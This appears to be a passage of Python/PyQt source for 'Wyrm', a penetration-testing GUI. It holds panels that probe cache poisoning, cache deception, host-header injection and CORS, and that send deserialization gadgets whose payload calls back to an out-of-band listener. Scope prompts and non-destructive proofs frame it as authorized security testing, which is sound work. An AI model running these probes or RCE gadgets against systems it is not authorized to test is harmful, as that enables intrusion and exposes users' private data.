        header = self.cp_header.currentText()
        timeout = float(self.cp_timeout.value())
        token = secrets.token_hex(4)
        mark = cachepoison.canary(token)
        busted = cachepoison.cache_buster(base, token)
        send_headers = {header: cachepoison.header_value(header, mark)}
        self.cp_out.setHtml("<p style='color:#8d8d8d'>Poisoning a cache-busted key, then re-fetching without the "
                            "header…</p>")

        def work():
            poison = cachepoison.send(busted, send_headers, timeout=timeout)
            victim = cachepoison.send(busted, None, timeout=timeout)
            return poison, victim

        self.win.runner.run(work, lambda ok, r: self._cachepoison_show(ok, r, header, mark, busted))

    def _cachepoison_show(self, ok, result, header, mark, busted):
        if not ok:
            self.cp_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Probe failed: "
                                f"{escape(str(result))}</pre>")
            return
        poison, victim = result
        vd = cachepoison.verdict(poison, victim, mark)
        if vd["confirmed"]:
            colour, head = "#da1e28", f"⚠ Cache poisoning confirmed via {header}"
        elif vd["reflected"]:
            colour, head = "#ff832b", f"Reflected via {header} — not yet confirmed"
        else:
            colour, head = "#24a148", f"No reflection via {header}"
        state = cachepoison.cache_state(poison.get("headers", {}))
        self.cp_out.setHtml(
            f"<p style='color:{colour}'><b>{escape(head)}</b></p>"
            f"<p>{escape(vd['detail'])}</p>"
            f"<p style='color:#8d8d8d'><b>Cache-busted key:</b> {escape(busted)}<br>"
            f"<b>Poison request:</b> HTTP {poison.get('status')} · "
            f"{'cacheable' if vd['cacheable'] else 'not marked cacheable'} · cache {escape(state)} · "
            f"canary {'reflected' if vd['reflected'] else 'absent'}<br>"
            f"<b>Follow-up (no header):</b> HTTP {victim.get('status')} · "
            f"canary {'SERVED from cache' if vd['served'] else 'absent'}</p>"
            "<p style='color:#8d8d8d'>Caches are probabilistic — re-run, or try another unkeyed header, if a "
            "reflection didn't persist. Report only the cache-busted proof; do not poison the live key.</p>")

    # ----------------------------------------------------------------- Cache Deception (private page cached)
    def _cachedeception(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel("<b>Prove a web cache deception</b> — a private, authenticated page cached under an "
                      "attacker-chosen path. You play both roles: Wyrm fetches a sensitive page <b>with</b> your "
                      "session, grafts a bogus static-looking suffix carrying a unique token (so it only caches "
                      "<i>its own</i> key), then re-fetches that crafted URL <b>without</b> your session. If your "
                      "<b>marker</b> comes back unauthenticated, a shared cache leaked private data: <b>confirmed</b>. "
                      "In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        urow = QHBoxLayout()
        urow.addWidget(QLabel("Sensitive URL"))
        self.cd_url = mono(QLineEdit())
        self.cd_url.setPlaceholderText("https://app.target/account")
        urow.addWidget(self.cd_url, 1)
        v.addLayout(urow)

        mrow = QHBoxLayout()
        mrow.addWidget(QLabel("Marker"))
        self.cd_marker = mono(QLineEdit())
        self.cd_marker.setPlaceholderText("a string only you see when logged in — your email, username, account id")
        self.cd_marker.setToolTip("The authenticated-only text whose leak proves the deception. Wyrm checks it is "
                                  "present in your logged-in page first, then watches for it in the session-less fetch.")
        mrow.addWidget(self.cd_marker, 1)
        mrow.addWidget(QLabel("Timeout"))
        self.cd_timeout = QSpinBox()
        self.cd_timeout.setRange(5, 30)
        self.cd_timeout.setValue(15)
        self.cd_timeout.setSuffix(" s")
        mrow.addWidget(self.cd_timeout)
        v.addLayout(mrow)

        v.addWidget(QLabel("Session headers (your login — Cookie / Authorization, one per line)"))
        self.cd_session = mono(QPlainTextEdit())
        self.cd_session.setPlaceholderText("Cookie: session=…\nAuthorization: Bearer …")
        self.cd_session.setFixedHeight(64)
        v.addWidget(self.cd_session)

        brow = QHBoxLayout()
        b = QPushButton("Prove deception")
        b.setToolTip("Fetch the page authenticated, then the crafted URLs with and without your session")
        b.clicked.connect(self._cachedeception_run)
        brow.addWidget(b)
        brow.addStretch(1)
        v.addLayout(brow)

        self.cd_out = QTextBrowser()
        self.cd_out.setOpenLinks(False)
        v.addWidget(self.cd_out, 1)
        return w

    def _cachedeception_guard(self, host: str) -> bool:
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Run a cache-deception probe on an out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "Cache-deception probes send your own session to crafted URLs. Only test systems you are authorized "
                "to test. Proceed?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _cachedeception_run(self):
        raw = self.cd_url.text().strip()
        marker = self.cd_marker.text().strip()
        if not raw:
            self.win.toast("Enter the sensitive URL first.", 3000)
            return
        if not marker:
            self.win.toast("Enter a marker — the authenticated-only string whose leak proves the bug.", 3500)
            return
        u = urlparse(raw if "://" in raw else "https://" + raw)
        host = u.hostname
        if not host:
            self.win.toast("Enter a valid URL.", 3000)
            return
        if not self._cachedeception_guard(host):
            return
        base = raw if "://" in raw else "https://" + raw
        session = tools.parse_headers(self.cd_session.toPlainText())
        if not session:
            self.win.toast("Paste your session headers (Cookie / Authorization) so the baseline is authenticated.",
                           4000)
            return
        timeout = float(self.cd_timeout.value())
        token = secrets.token_hex(4)
        crafted = cachedeception.deception_urls(base, token)
        self.cd_out.setHtml("<p style='color:#8d8d8d'>Fetching the authenticated page, then each crafted URL with "
                            "and without your session…</p>")

        def work():
            baseline = cachedeception.send(base, session, timeout=timeout)
            rows = []
            for label, curl in crafted:
                authed = cachedeception.send(curl, session, timeout=timeout)
                anon = cachedeception.send(curl, None, timeout=timeout)
                rows.append((label, curl, authed, anon))
            return baseline, rows

        self.win.runner.run(work, lambda ok, r: self._cachedeception_show(ok, r, marker))

    def _cachedeception_show(self, ok, result, marker):
        if not ok:
            self.cd_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Probe failed: "
                                f"{escape(str(result))}</pre>")
            return
        baseline, rows = result
        parts = []
        if marker not in str(baseline.get("text", "")):
            parts.append("<p style='color:#ff832b'><b>Marker not found in the authenticated page.</b> Check your "
                         "session headers are valid and the marker string is exactly as it appears when logged in "
                         "— the proof can't tell a leak from a login page without it.</p>")
        confirmed = any(cachedeception.verdict(baseline, a, an, marker)["confirmed"] for _, _, a, an in rows)
        head = ("⚠ Cache deception confirmed — a session-less request received your private data"
                if confirmed else "No confirmed deception across the styles tried")
        parts.append(f"<p style='color:{'#da1e28' if confirmed else '#24a148'}'><b>{head}</b></p>")
        parts.append("<table cellpadding='4' style='border-collapse:collapse'>"
                     "<tr style='color:#8d8d8d'><th align='left'>Style</th><th align='left'>Origin served page</th>"
                     "<th align='left'>Cacheable</th><th align='left'>Leaked unauth'd</th></tr>")
        for label, curl, authed, anon in rows:
            vd = cachedeception.verdict(baseline, authed, anon, marker)
            if vd["confirmed"]:
                colour, verdict_txt = "#da1e28", "YES — confirmed"
            elif vd["swallowed"] and vd["cacheable"]:
                colour, verdict_txt = "#ff832b", "cacheable; retry"
            else:
                colour, verdict_txt = "#8d8d8d", "no"
            parts.append(
                f"<tr style='color:{colour}'><td>{escape(label)}</td>"
                f"<td>{'yes' if vd['swallowed'] else 'no'}</td>"
                f"<td>{'yes' if vd['cacheable'] else 'no'}</td>"
                f"<td><b>{verdict_txt}</b></td></tr>")
        parts.append("</table>")
        parts.append(f"<p style='color:#8d8d8d'>Tested {len(rows)} suffix styles on a unique token key — a real "
                     "victim's path was never cached. Caches are probabilistic: a 'cacheable; retry' row may confirm "
                     "on a second run. Report only the token-keyed proof.</p>")
        self.cd_out.setHtml("".join(parts))

    # ----------------------------------------------------------------- Host Header (spoofed host → sink)
    def _hostheader(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel("<b>Prove a host-header injection</b> reaches a sensitive sink. Wyrm sends the request with "
                      "each host header (<code>Host</code>, <code>X-Forwarded-Host</code>…) set to a unique canary "
                      "domain and reports <b>where</b> it comes back — a <b>Location</b> redirect, a "
                      "<b>Set-Cookie</b>, another header, or an absolute link in the body (password-reset-link "
                      "poisoning) — ranked by severity. <b>Non-destructive</b> — it only reflects a canary host, "
                      "never triggers a real reset or poisons a cache. In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        urow = QHBoxLayout()
        urow.addWidget(QLabel("Target"))
        self.hh_url = mono(QLineEdit())
        self.hh_url.setPlaceholderText("https://app.target/password-reset")
        urow.addWidget(self.hh_url, 1)
        urow.addWidget(QLabel("Timeout"))
        self.hh_timeout = QSpinBox()
        self.hh_timeout.setRange(5, 30)
        self.hh_timeout.setValue(15)
        self.hh_timeout.setSuffix(" s")
        urow.addWidget(self.hh_timeout)
        v.addLayout(urow)

        v.addWidget(QLabel("Extra headers (optional — e.g. a session Cookie to reach an authenticated endpoint)"))
        self.hh_headers = mono(QPlainTextEdit())
        self.hh_headers.setPlaceholderText("Cookie: session=…")
        self.hh_headers.setFixedHeight(56)
        v.addWidget(self.hh_headers)

        brow = QHBoxLayout()
        b = QPushButton("Probe host headers")
        b.setToolTip("Send the request once per host header with a canary domain and classify each reflection")
        b.clicked.connect(self._hostheader_run)
        brow.addWidget(b)
        self.hh_add = QPushButton("Add to findings")
        self.hh_add.setToolTip("Save the worst host-header reflection as a report finding")
        self.hh_add.clicked.connect(self._hostheader_add_finding)
        self.hh_add.setEnabled(False)
        brow.addWidget(self.hh_add)
        brow.addStretch(1)
        v.addLayout(brow)

        self.hh_out = QTextBrowser()
        self.hh_out.setOpenLinks(False)
        v.addWidget(self.hh_out, 1)
        self._hh_finding = None
        return w

    def _hostheader_guard(self, host: str) -> bool:
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Run a host-header probe on an out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "Host-header probes send a spoofed authority header. Only test systems you are authorized to "
                "test. Proceed?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _hostheader_run(self):
        raw = self.hh_url.text().strip()
        if not raw:
            self.win.toast("Enter the target URL first.", 3000)
            return
        u = urlparse(raw if "://" in raw else "https://" + raw)
        host = u.hostname
        if not host:
            self.win.toast("Enter a valid URL.", 3000)
            return
        if not self._hostheader_guard(host):
            return
        base = raw if "://" in raw else "https://" + raw
        self._hh_url = base
        self._hh_finding = None
        self.hh_add.setEnabled(False)
        extra = tools.parse_headers(self.hh_headers.toPlainText())
        timeout = float(self.hh_timeout.value())
        token = secrets.token_hex(4)
        mark = hostheader.canary(token)
        self.hh_out.setHtml("<p style='color:#8d8d8d'>Sending the request once per host header with a canary "
                            "domain…</p>")

        def work():
            rows = []
            for hdr in hostheader.HOST_HEADERS:
                headers = dict(extra)
                headers[hdr] = mark
                resp = hostheader.send(base, headers, timeout=timeout)
                rows.append((hdr, resp))
            return rows

        self.win.runner.run(work, lambda ok, r: self._hostheader_show(ok, r, mark))

    def _hostheader_show(self, ok, result, mark):
        if not ok:
            self.hh_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Probe failed: "
                                f"{escape(str(result))}</pre>")
            return
        verdicts = [hostheader.verdict(resp, mark, hdr) for hdr, resp in result]
        worst = max((v["severity"] for v in verdicts), default=0)
        if worst >= 2:
            colour, head = "#da1e28", "⚠ Spoofed host reaches a sensitive sink"
        elif worst == 1:
            colour, head = "#ff832b", "Spoofed host is reflected — lower-severity sink"
        else:
            colour, head = "#24a148", "No host-header reflection across the headers tried"
        parts = [f"<p style='color:{colour}'><b>{head}</b></p>"]
        for v in verdicts:
            if not v["vulnerable"]:
                parts.append(f"<p style='color:#8d8d8d'><b>{escape(v['header'])}</b> — not reflected</p>")
                continue
            sev_colour = "#da1e28" if v["severity"] >= 2 else "#ff832b"
            parts.append(f"<p style='color:{sev_colour}'><b>{escape(v['header'])}</b> — {escape(v['detail'])}</p>")
            parts.append("<ul style='margin-top:0'>")
            for s in v["sinks"]:
                parts.append(f"<li style='color:#8d8d8d'><b>{escape(s['where'])}</b>: "
                             f"<code>{escape(s['detail'][:300])}</code></li>")
            parts.append("</ul>")
        parts.append("<p style='color:#8d8d8d'>A canary host in a redirect or reset link is password-reset / "
                     "open-redirect poisoning — confirm the sink is reachable by a victim before reporting. This "
                     "probe never fires a real reset email or poisons a shared cache.</p>")
        self.hh_out.setHtml("".join(parts))
        # Offer to save the worst reflection as a finding.
        hits = [v for v in verdicts if v["vulnerable"]]
        if hits:
            top = max(hits, key=lambda v: v["severity"])
            sev = {3: "high", 2: "medium", 1: "low"}.get(top["severity"], "low")
            ev = []
            for v in hits:
                ev.append(f"[{v['header']}] {v['detail']}")
                ev += [f"    {s['where']}: {s['detail'][:300]}" for s in v["sinks"]]
            self._hh_finding = {
                "title": f"Host-header injection via {top['header']}",
                "severity": sev,
                "url": getattr(self, "_hh_url", ""),
                "description": "A spoofed host header is reflected into a security-sensitive sink. " + top["detail"],
                "evidence": "Host-header reflection probe (canary host):\n" + "\n".join(ev),
            }
            self.hh_add.setEnabled(True)
        else:
            self._hh_finding = None
            self.hh_add.setEnabled(False)

    def _hostheader_add_finding(self):
        f = getattr(self, "_hh_finding", None)
        if not f:
            return
        self.win.add_finding_dialog(title=f["title"], severity=f["severity"], url=f["url"],
                                    description=f["description"], evidence=f["evidence"])

    # ----------------------------------------------------------------- CORS misconfiguration prober
    _CORS_COLOURS = {"critical": "#da1e28", "high": "#da1e28", "medium": "#ff832b", "low": "#f1c21b",
                     "info": "#8d8d8d", "safe": "#24a148"}

    def _cors(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel(
            "<b>Probe CORS trust.</b> Wyrm requests the endpoint once per forged <code>Origin</code> (an arbitrary "
            "site, <code>null</code>, your-domain-as-a-prefix, an arbitrary subdomain, an http downgrade) and "
            "classifies the <code>Access-Control-Allow-Origin</code> / <code>Allow-Credentials</code> it gets back. "
            "A reflected origin <b>with credentials</b> lets any site read this user's authenticated responses. "
            "<b>Non-destructive</b> — it only sets an Origin header and reads CORS headers. In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        urow = QHBoxLayout()
        urow.addWidget(QLabel("Target"))
        self.cr_url = mono(QLineEdit())
        self.cr_url.setPlaceholderText("https://api.target/account")
        urow.addWidget(self.cr_url, 1)
        urow.addWidget(QLabel("Timeout"))
        self.cr_timeout = QSpinBox()
        self.cr_timeout.setRange(5, 30)
        self.cr_timeout.setValue(15)
        self.cr_timeout.setSuffix(" s")
        urow.addWidget(self.cr_timeout)
        v.addLayout(urow)

        v.addWidget(QLabel("Extra headers (optional — e.g. a session Cookie to reach an authenticated endpoint)"))
        self.cr_headers = mono(QPlainTextEdit())
        self.cr_headers.setPlaceholderText("Cookie: session=…")
        self.cr_headers.setFixedHeight(56)
        v.addWidget(self.cr_headers)

        brow = QHBoxLayout()
        b = QPushButton("Probe CORS")
        b.setToolTip("Send the request once per forged Origin and classify the CORS response")
        b.clicked.connect(self._cors_run)
        brow.addWidget(b)
        self.cr_add = QPushButton("Add to findings")
        self.cr_add.setToolTip("Save the worst CORS result as a report finding")
        self.cr_add.clicked.connect(self._cors_add_finding)
        self.cr_add.setEnabled(False)
        brow.addWidget(self.cr_add)
        brow.addStretch(1)
        v.addLayout(brow)

        self.cr_out = QTextBrowser()
        self.cr_out.setOpenLinks(False)
        v.addWidget(self.cr_out, 1)
        self._cors_finding = None
        return w

    def _cors_guard(self, host: str) -> bool:
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Run a CORS probe on an out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "The CORS probe sends requests with forged Origin headers. Only test systems you are authorized "
                "to test. Proceed?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _cors_run(self):
        raw = self.cr_url.text().strip()
        if not raw:
            self.win.toast("Enter the target URL first.", 3000)
            return
        base = raw if "://" in raw else "https://" + raw
        host = urlparse(base).hostname
        if not host:
            self.win.toast("Enter a valid URL.", 3000)
            return
        if not self._cors_guard(host):
            return
        self._cors_url = base
        self._cors_finding = None
        self.cr_add.setEnabled(False)
        origins = cors.probe_origins(base)
        extra = tools.parse_headers(self.cr_headers.toPlainText())
        timeout = float(self.cr_timeout.value())
        px = self.win.proxies() if hasattr(self.win, "proxies") else None
        vf = self.win.verify_tls() if hasattr(self.win, "verify_tls") else True
        self.cr_out.setHtml("<p style='color:#8d8d8d'>Requesting the endpoint once per forged Origin…</p>")

        def work():
            import requests
            rows = []
            for o in origins:
                headers = dict(extra)
                headers["Origin"] = o["origin"]
                r = requests.get(base, headers=headers, timeout=timeout, proxies=px, verify=vf,
                                 allow_redirects=False)
                rows.append({"origin": o["origin"], "label": o["label"], "note": o["note"],
                             "result": cors.classify(o["origin"], dict(r.headers))})
            # A preflight (OPTIONS) probe with the arbitrary origin — catches a permissive credentialed write
            # that the simple GET check misses.
            atk = "https://" + cors.ATTACKER
            try:
                hdrs = dict(extra)
                hdrs.update({"Origin": atk, "Access-Control-Request-Method": "PUT",
                             "Access-Control-Request-Headers": "x-wyrm-probe"})
                pr = requests.options(base, headers=hdrs, timeout=timeout, proxies=px, verify=vf,
                                      allow_redirects=False)
                rows.append({"origin": atk, "label": "Preflight (OPTIONS, PUT)",
                             "note": "Whether a credentialed cross-origin write is approved.",
                             "result": cors.classify_preflight(atk, dict(pr.headers))})
            except requests.RequestException:
                pass   # a server that rejects OPTIONS outright is fine — just skip the preflight row
            return rows

        self.win.runner.run(work, self._cors_show)

    def _cors_show(self, ok, result):
        if not ok:
            self.cr_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Probe failed: "
                                f"{escape(str(result))}</pre>")
            return
        v = cors.verdict(result)
        sev = v["severity"]
        if v["vulnerable"]:
            head = f"⚠ CORS misconfiguration — worst case: {sev.upper()}"
        elif sev in ("low",):
            head = "Minor CORS exposure — review"
        else:
            head = "No exploitable CORS misconfiguration across the origins tried"
        parts = [f"<p style='color:{self._CORS_COLOURS.get(sev, '#8d8d8d')}'><b>{escape(head)}</b></p>"]
        for row in result:
            r = row["result"]
            c = self._CORS_COLOURS.get(r["severity"], "#8d8d8d")
            acao = r["acao"] or "—"
            creds = " · <code>Allow-Credentials: true</code>" if r["acac"] else ""
            parts.append(
                f"<p style='margin-bottom:2px'><b>{escape(row['label'])}</b> "
                f"<code>{escape(row['origin'])}</code> → <span style='color:{c}'><b>{escape(r['severity'].upper())}"
                f"</b></span></p>"
                f"<p style='margin-top:0;color:#8d8d8d'>ACAO: <code>{escape(acao)}</code>{creds}<br>"
                f"{escape(r['title'])} — {escape(r['detail'])}</p>")
        parts.append("<p style='color:#8d8d8d'>Confirm a reflected-with-credentials result by reading an "
                     "authenticated response from an attacker origin before reporting. The last row is a preflight "
                     "(OPTIONS) check — a credentialed cross-origin write approved there is worse than a simple "
                     "read.</p>")
        self.cr_out.setHtml("".join(parts))
        # Offer to save a reportable result (anything above safe) as a finding.
        if sev in ("critical", "high", "medium", "low"):
            lines = [f"{row['label']} ({row['origin']}): ACAO={row['result']['acao'] or '—'}"
                     f"{' +credentials' if row['result']['acac'] else ''} [{row['result']['severity']}] "
                     f"{row['result']['title']}" for row in result]
            worst = v.get("worst") or {}
            wr = worst.get("result", {})
            self._cors_finding = {
                "title": f"CORS misconfiguration: {wr.get('title', 'permissive cross-origin policy')}",
                "severity": sev,
                "url": getattr(self, "_cors_url", ""),
                "description": "Probed the endpoint with forged Origin headers; "
                               + (wr.get("detail", "") or "the server returned a permissive CORS policy."),
                "evidence": "Forged-Origin CORS probe results:\n" + "\n".join(lines),
            }
            self.cr_add.setEnabled(True)
        else:
            self._cors_finding = None
            self.cr_add.setEnabled(False)

    def _cors_add_finding(self):
        f = getattr(self, "_cors_finding", None)
        if not f:
            return
        self.win.add_finding_dialog(title=f["title"], severity=f["severity"], url=f["url"],
                                    description=f["description"], evidence=f["evidence"])

    # ---------------------------------------------------------------- Deserialize → RCE (OOB-confirmed)
    def _deser(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel(
            "<b>Deserialization → RCE proof.</b> Prove an insecure-deserialization sink runs code — "
            "<b>non-destructively</b>. Wyrm builds a gadget whose only action is a single callback to your "
            "<b>OOB listener</b>; a hit there confirms remote code execution without reading, writing or harming "
            "anything on the target. Paste a captured serialized value to identify the format, or pick one. "
            "In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        v.addWidget(QLabel("Captured serialized value (optional — to auto-detect the format)"))
        self.ds_sample = mono(QPlainTextEdit())
        self.ds_sample.setPlaceholderText('rO0AB… (Java) · O:4:"User"… (PHP) · a base64 cookie …')
        self.ds_sample.setFixedHeight(52)
        v.addWidget(self.ds_sample)

        frow = QHBoxLayout()
        db = QPushButton("Detect format")
        db.setToolTip("Identify the serialization format of the pasted blob")
        db.clicked.connect(self._deser_detect)
        frow.addWidget(db)
        frow.addWidget(QLabel("Format"))
        self.ds_fmt = QComboBox()
        self.ds_fmt.addItems(["python_pickle", "nodejs", "java", "php", "dotnet", "ruby_marshal"])
        frow.addWidget(self.ds_fmt)
        frow.addStretch(1)
        v.addLayout(frow)

        trow = QHBoxLayout()
        trow.addWidget(QLabel("Target"))
        self.ds_url = mono(QLineEdit())
        self.ds_url.setPlaceholderText("https://app.target/api/profile")
        trow.addWidget(self.ds_url, 1)
        v.addLayout(trow)

        irow = QHBoxLayout()
        irow.addWidget(QLabel("Inject via"))
        self.ds_where = QComboBox()
        self.ds_where.addItems(["Cookie", "Query param", "Body form field", "Body (raw)"])
        irow.addWidget(self.ds_where)
        irow.addWidget(QLabel("Name"))
        self.ds_name = mono(QLineEdit())
        self.ds_name.setPlaceholderText("session / data")
        self.ds_name.setFixedWidth(150)
        irow.addWidget(self.ds_name)
        irow.addWidget(QLabel("Watch"))
        self.ds_timeout = QSpinBox()
        self.ds_timeout.setRange(5, 60)
        self.ds_timeout.setValue(20)
        self.ds_timeout.setSuffix(" s")
        irow.addWidget(self.ds_timeout)
        irow.addStretch(1)
        v.addLayout(irow)

        v.addWidget(QLabel("Payload to send (Wyrm fills this for pickle / node; for java / php / .NET run the "
                           "generator it shows, then paste the blob here)"))
        self.ds_blob = mono(QPlainTextEdit())
        self.ds_blob.setFixedHeight(52)
        v.addWidget(self.ds_blob)

        brow = QHBoxLayout()
        bb = QPushButton("Build proof payload")
        bb.setToolTip("Arm an OOB callback token and build the benign gadget for the chosen format")
        bb.clicked.connect(self._deser_build)
        brow.addWidget(bb)
        sb = QPushButton("Send && watch OOB")
        sb.setObjectName("Primary")
        sb.setToolTip("Inject the payload at the target and watch the OOB listener for the callback")
        sb.clicked.connect(self._deser_send)
        brow.addWidget(sb)
        brow.addStretch(1)
        v.addLayout(brow)

        self.ds_out = QTextBrowser()
        self.ds_out.setOpenLinks(False)
        v.addWidget(self.ds_out, 1)
        return w

    def _deser_guard(self, host: str) -> bool:
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Send a deserialization gadget to an out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "This sends a code-execution gadget (its only action is a benign OOB callback). Only test "
                "systems you are authorized to test. Proceed?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _deser_detect(self):
        val = self.ds_sample.toPlainText().strip()
        if not val:
            self.win.toast("Paste a captured serialized value first.", 3000)
            return
        hit = deser.detect_serialized(val)
        if not hit:
            self.ds_out.setHtml("<p style='color:#ff832b'>Not a recognised serialized blob. If you know the "
                                "platform, pick the format manually.</p>")
            return
        self.ds_fmt.setCurrentText(hit["format"])
        self.ds_out.setHtml(f"<p style='color:#24a148'>Detected <b>{escape(hit['format'])}</b> — "
                            f"{escape(hit['desc'])} ({escape(hit['encoded'])}).</p>")

    def _deser_oob(self):
        """The OOB Interactions panel, if the listener is running; else None (with a toast telling the user)."""
        oobp = getattr(getattr(self.win, "security", None), "oob", None)
        if oobp is None or not oobp.oob_active():
            self.ds_out.setHtml("<p style='color:#ff832b'>Start the <b>OOB Interactions</b> listener first "
                                "(OOB Interactions tab → Start) — the proof needs a callback URL.</p>")
            return None
        return oobp

    def _deser_build(self):
        oobp = self._deser_oob()
        if oobp is None:
            return
        token = secrets.token_hex(5)
        url = oobp.oob_payload(token)
        if not url:
            self.ds_out.setHtml("<p style='color:#ff832b'>OOB listener isn't ready — open OOB Interactions and "
                                "Start it.</p>")
            return
        self._ds_token = token
        fmt = self.ds_fmt.currentText()
        p = deser.proof_payload(fmt, url)
        parts = [f"<p><b>Format:</b> {escape(fmt)}</p>",
                 f"<p><b>Benign command:</b> <code>{escape(p['cmd'])}</code></p>"]
        if p.get("ready"):
            self.ds_blob.setPlainText(p["blob"])
            parts.append(f"<p style='color:#24a148'>Payload ready in the box below ({escape(p['encoded'])}). "
                         "Press <b>Send &amp; watch OOB</b>.</p>")
        else:
            parts.append(f"<p style='color:#ff832b'>Wyrm can't craft a {escape(fmt)} gadget chain itself — run "
                         f"<b>{escape(p['tool'])}</b>:</p>"
                         f"<pre style='white-space:pre-wrap'>{escape(p['generator'])}</pre>"
                         "<p>then paste the resulting blob into the Payload box and Send.</p>")
        parts.append(f"<p style='color:#8d8d8d'>{escape(p['note'])}<br>Callback token: "
                     f"<code>{escape(token)}</code></p>")
        self.ds_out.setHtml("".join(parts))

    def _deser_send(self):
        raw = self.ds_url.text().strip()
        blob = self.ds_blob.toPlainText().strip()
        if not raw or not blob:
            self.win.toast("Need a target URL and a payload — press ‘Build proof payload’ first.", 3500)
            return
        u = urlparse(raw if "://" in raw else "https://" + raw)
        host = u.hostname
        if not host:
            self.win.toast("Enter a valid URL.", 3000)
            return
        token = getattr(self, "_ds_token", None)
        oobp = self._deser_oob()
        if not token or oobp is None:
            if oobp is not None:
                self.ds_out.setHtml("<p style='color:#ff832b'>Press <b>Build proof payload</b> first — it arms the "
                                    "OOB callback token.</p>")
            return
        if not self._deser_guard(host):
            return
        base = raw if "://" in raw else "https://" + raw
        where = self.ds_where.currentText()
        name = self.ds_name.text().strip() or "data"
        timeout = float(self.ds_timeout.value())
        px = self.win.proxies() if hasattr(self.win, "proxies") else None
        vf = self.win.verify_tls() if hasattr(self.win, "verify_tls") else True
        self.ds_out.setHtml("<p style='color:#8d8d8d'>Sending the gadget and watching the OOB listener for a "
                            "callback…</p>")

        def work():
            import time as _t
            from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

            import requests
            headers, data, target, method = {}, None, base, "GET"
            if where == "Cookie":
                headers["Cookie"] = f"{name}={blob}"
            elif where == "Query param":
                sp = urlsplit(base)
                q = dict(parse_qsl(sp.query))
                q[name] = blob
                target = urlunsplit((sp.scheme, sp.netloc, sp.path, urlencode(q), sp.fragment))
            elif where == "Body form field":
                data, method = {name: blob}, "POST"
            else:  # Body (raw)
                data, method = blob.encode("utf-8", "ignore"), "POST"
            sent, err = True, ""
            try:
                requests.request(method, target, headers=headers, data=data, timeout=min(timeout, 20.0),
                                 proxies=px, verify=vf, allow_redirects=False)
            except Exception as e:  # noqa: BLE001 - network/TLS errors are reported, not raised
                sent, err = False, str(e)
            hit, waited = False, 0.0
            while waited < timeout:            # poll the OOB listener for our callback token
                if oobp.oob_hit(token):
                    hit = True
                    break
                _t.sleep(0.5)
                waited += 0.5
            return {"sent": sent, "err": err, "hit": hit}

        self.win.runner.run(work, self._deser_show)

    def _deser_show(self, ok, result):
        if not ok:
            self.ds_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Send failed: "
                                f"{escape(str(result))}</pre>")
            return
        v = deser.verdict(result["hit"])
        if v["confirmed"]:
            colour, head = "#da1e28", "⚠ RCE confirmed — the sink deserialized our gadget and ran the callback"
        elif result["sent"]:
            colour, head = "#8d8d8d", "Payload sent — no callback within the watch window"
        else:
            colour, head = "#ff832b", "Could not send the payload"
        parts = [f"<p style='color:{colour}'><b>{escape(head)}</b></p>",
                 f"<p style='color:#8d8d8d'>{escape(v['detail'])}</p>"]
        if not result["sent"] and result.get("err"):
            parts.append(f"<pre style='color:#da1e28;white-space:pre-wrap'>{escape(result['err'])}</pre>")
        parts.append("<p style='color:#8d8d8d'>No callback doesn't clear the target — try another injection point "
                     "or gadget family (the chain must match a library the target loads). The payload only fetches "
                     "your OOB URL; it changes nothing on the target.</p>")
        self.ds_out.setHtml("".join(parts))

    # ---------------------------------------------------------------- Server-side template injection (SSTI)
    def _ssti(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel(
            "<b>Server-side template injection proof.</b> Turn a <i>suspected</i> SSTI into a confirmed one — "
            "<b>non-destructively</b>. Wyrm sends an arithmetic expression per template syntax "
            "(<code>{{a*b}}</code>, <code>${a*b}</code>, <code>#{a*b}</code>…) with <b>fresh random</b> operands: "
            "if the <i>product</i> comes back but the literal does not, the server evaluated it — that is SSTI, not "
            "plain reflection. A second probe fingerprints the engine; then, opt-in, Wyrm builds that engine's "
            "RCE gadget whose only action is a single <b>OOB callback</b>. In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

